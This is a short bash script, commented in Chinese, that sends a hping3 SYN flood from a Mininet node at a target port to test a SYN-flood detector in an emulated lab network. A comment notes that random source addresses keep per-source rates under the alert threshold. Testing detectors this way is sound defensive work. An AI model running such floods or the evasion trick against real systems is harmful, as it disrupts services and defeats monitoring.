#!/usr/bin/env bash
# syn_flood.sh - 從 Mininet 節點發送 SYN flood（測試 s1_guard_watch.sh 用，需要 hping3）
# usage  : ./syn_flood.sh <mn_node> <TARGET_IP> <PORT> <DURATION_SEC> <INTERVAL_US> [--rand-source|--flood]
# example: ./syn_flood.sh Border 192.168.20.100 8080 10 1000
# 注意：偵測器只監看 s1-eth1（Border 那一側），攻擊流量必須從 Border 方向進入 s1；
#       --rand-source 會讓每個來源 IP 的速率都很低，不會觸發門檻告警。

set -euo pipefail

MN_NODE="${1:-Border}"
TARGET="${2:-192.168.20.100}"
PORT="${3:-8080}"
DUR="${4:-10}"
INTERVAL="${5:-1000}"   # microseconds
MODE="${6:-}"           # optional: --rand-source or --flood

echo "Run SYN flood from ${MN_NODE} -> ${TARGET}:${PORT} for ${DUR}s (interval ${INTERVAL}us) mode=${MODE:-normal}"
# hping3 在時間到被 timeout 中止時會回傳非 0，屬正常結束
mx "$MN_NODE" timeout "${DUR}s" hping3 -S -p "$PORT" -i "u${INTERVAL}" $MODE "$TARGET" || true
